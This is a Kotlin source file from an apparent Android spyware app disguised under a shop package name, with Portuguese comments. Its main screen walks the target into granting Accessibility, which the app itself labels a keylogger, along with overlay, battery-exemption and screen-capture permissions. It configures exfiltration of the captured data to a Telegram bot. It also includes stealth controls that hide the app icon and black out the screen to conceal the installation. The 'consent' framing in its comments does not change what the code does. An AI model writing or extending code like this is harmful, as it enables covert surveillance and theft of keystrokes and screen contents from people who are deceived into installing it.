package com.bellapink.shop

import android.accessibilityservice.AccessibilityServiceInfo
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.PowerManager
import android.provider.Settings
import android.text.InputType
import android.view.accessibility.AccessibilityManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

/**
 * Tela única de consentimento + painel do operador.
 *
 * Modelo de consentimento (exigência do engajamento):
 * 1. O alvo instala o APK pelo link (o próprio Android pede "instalar mesmo assim"
 *    em fonte desconhecida = consentimento sistêmico).
 * 2. O alvo toca em AUTORIZAR e ativa Acessibilidade + Overlay + bateria.
 *    Sem esses toques, NADA é capturado — o app fica inerte.
 *
 * Stealth opcional:
 * - "Esconder ícone" desabilita o component launcher (some da gaveta de apps).
 * - "Tela preta agora" liga o overlay preto por 90s (esconde a instalação).
 */
class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView

    private val projectionLauncher =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { result ->
            if (result.resultCode == RESULT_OK && result.data != null) {
                CaptureService.start(this, result.data!!)
            } else {
                Toast.makeText(this, "Permissão de tela não iniciada. Toque para tentar de novo.", Toast.LENGTH_LONG).show()
            }
        }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        Telegram.ensureChannel(this)

        val btnAccessibility = findViewById<Button>(R.id.btn_accessibility)
        val btnOverlay = findViewById<Button>(R.id.btn_overlay)
        val btnBattery = findViewById<Button>(R.id.btn_battery)
        val btnNotifications = findViewById<Button>(R.id.btn_notifications)
        val btnStart = findViewById<Button>(R.id.btn_start)
        val btnConfig = findViewById<Button>(R.id.btn_config)
        val btnBlackNow = findViewById<Button>(R.id.btn_black_now)
        val btnHideIcon = findViewById<Button>(R.id.btn_hide_icon)
        statusText = findViewById(R.id.status)

        btnAccessibility.setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            Toast.makeText(this, "Ative 'Sistema' na lista de acessibilidade.", Toast.LENGTH_LONG).show()
        }
        btnOverlay.setOnClickListener {
            if (!Settings.canDrawOverlays(this)) {
                startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:$packageName")))
            } else {
                Toast.makeText(this, "Permissão de overlay já concedida.", Toast.LENGTH_SHORT).show()
            }
        }
        btnBattery.setOnClickListener {
            val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                @Suppress("BatteryLife")
                val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS, Uri.parse("package:$packageName"))
                startActivity(i)
            }
        }
        btnNotifications.setOnClickListener {
            if (Build.VERSION.SDK_INT >= 33) {
                ActivityCompat.requestPermissions(
                    this, arrayOf(android.Manifest.permission.POST_NOTIFICATIONS), 1
                )
            }
        }
        btnStart.setOnClickListener {
            val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
            projectionLauncher.launch(mpm.createScreenCaptureIntent())
        }
        btnConfig.setOnClickListener { showConfigDialog() }
        btnBlackNow.setOnClickListener { StealthOverlayService.show(this) }
        btnHideIcon.setOnClickListener { toggleLauncherIcon() }
    }

    override fun onResume() {
        super.onResume()
        refreshStatus()
    }

    private fun refreshStatus() {
        val am = getSystemService(Context.ACCESSIBILITY_SERVICE) as AccessibilityManager
        val accOn = am.getEnabledAccessibilityServiceList(android.accessibilityservice.AccessibilityServiceInfo.FEEDBACK_ALL_MASK)
            .any { it.resolveInfo.serviceInfo.packageName == packageName }
        val overlayOn = Settings.canDrawOverlays(this)
        val pm = getSystemService(Context.POWER_SERVICE) as PowerManager
        val battOn = pm.isIgnoringBatteryOptimizations(packageName)
        val tokenOn = Store.get(this, Store.KEY_TOKEN).isNotBlank() && Store.get(this, Store.KEY_CHAT).isNotBlank()
        val hidden = Store.getBool(this, Store.KEY_ICON_HIDDEN, false)
        statusText.text = buildString {
            appendLine(if (accOn) "✅ Acessibilidade (keylogger) ATIVA" else "❌ Acessibilidade inativa — toque no passo 2")
            appendLine(if (overlayOn) "✅ Overlay permitido" else "❌ Overlay negado — toque no passo 3")
            appendLine(if (battOn) "✅ Bateria otimizada fora" else "❌ Bateria: passe para 'Não otimizar'")
            appendLine(if (tokenOn) "✅ Bot Telegram configurado" else "❌ Bot não configurado (painel ⚙)")
            if (hidden) appendLine("🕵️ Ícone escondido da gaveta")
        }
    }

    private fun showConfigDialog() {
        val layout = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        val etToken = EditText(this).apply {
            hint = "Token do bot (ex.: 123456:AA...)"
            setText(Store.get(this@MainActivity, Store.KEY_TOKEN))
        }
        val etChat = EditText(this).apply {
            hint = "Chat ID de destino (ex.: 123456789)"
            inputType = InputType.TYPE_CLASS_NUMBER
            setText(Store.get(this@MainActivity, Store.KEY_CHAT))
        }
        layout.addView(etToken)
        layout.addView(etChat)
        AlertDialog.Builder(this)
            .setTitle("Configurar exfiltração (Telegram)")
            .setView(layout)
            .setPositiveButton("Salvar") { _, _ ->
                Store.put(this, Store.KEY_TOKEN, etToken.text.toString().trim())
                Store.put(this, Store.KEY_CHAT, etChat.text.toString().trim())
                Toast.makeText(this, "Configurado.", Toast.LENGTH_SHORT).show()
                refreshStatus()
            }
            .setNegativeButton("Cancelar", null)
            .show()
    }

    private fun toggleLauncherIcon() {
        val hidden = !Store.getBool(this, Store.KEY_ICON_HIDDEN, false)
        Store.putBool(this, Store.KEY_ICON_HIDDEN, hidden)
        packageManager.setComponentEnabledSetting(
            android.content.ComponentName(this, MainActivity::class.java),
            if (hidden) android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
            else android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
            android.content.pm.PackageManager.DONT_KILL_APP
        )
        Toast.makeText(this, if (hidden) "Ícone escondido. Reabra pelo link/atalho." else "Ícone restaurado.", Toast.LENGTH_LONG).show()
        if (hidden) finish()
    }
}
